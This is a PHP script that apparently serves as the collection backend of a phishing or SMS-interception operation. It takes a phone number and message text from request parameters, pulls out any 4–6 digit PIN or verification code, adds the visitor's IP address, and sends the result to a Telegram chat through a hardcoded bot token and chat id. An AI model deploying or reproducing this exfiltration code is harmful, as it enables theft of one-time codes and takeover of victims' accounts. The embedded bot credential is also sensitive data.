<?php
$token = "8547419259:AAEZ6wCrPoeVfyg3tIDlb1HFAhT1guZ2WOA";
$id = -1003245291965;

$ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$target = isset($_GET['phone']) ? trim($_GET['phone']) : 'unknown';
$message = isset($_GET['info']) ? trim($_GET['info']) : '';

function html_escape($s) {
    return htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

$pin_code = null;
if (preg_match('/\d{4,6}/', $message, $matches)) {
    $pin_code = $matches[0];
}

$text = "💌 ᴍᴇꜱꜱᴀɢᴇ :\n\n" . html_escape($message) . "\n\n";

if ($pin_code !== null) {
    $text .= "🔎 ᴘɪɴ ᴄᴏᴅᴇ : <code>" . html_escape($pin_code) . "</code>\n\n";
}

$text .= "☎️ ᴘʜᴏɴᴇ : <code>" . html_escape($target) . "</code>\n\n";
$text .= "📟 ɪᴘ : <code>" . html_escape($ip) . "</code>";

$url = "https://api.telegram.org/bot{$token}/sendMessage?parse_mode=HTML&chat_id={$id}&text=" . rawurlencode($text);
@file_get_contents($url);

?>